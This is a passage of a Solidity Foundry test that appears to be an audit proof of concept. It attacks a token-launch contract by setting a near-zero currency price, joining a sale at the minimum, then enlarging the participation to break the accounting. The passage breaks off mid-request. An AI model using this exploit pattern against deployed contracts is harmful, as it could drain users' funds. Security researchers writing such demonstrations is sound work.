// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_39_L02_r2 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    bytes32 internal userId = keccak256("attackerUser");
    bytes32 internal p1 = keccak256("p1");
    bytes32 internal p2 = keccak256("p2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupGroupAndDustPrice();
        _fundAndApprove();
        _participateMin();
        _updateToLarge();
        _assertAccountingAndFinalize();
    }

    function _setupGroupAndDustPrice() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1, isEnabled: true})
        );
    }

    function _fundAndApprove() private {
        vm.prank(user1);
        currency.transfer(attacker, 1000 * 10 ** 18);

        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);
    }

    function _participateMin() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: p1,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 500 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt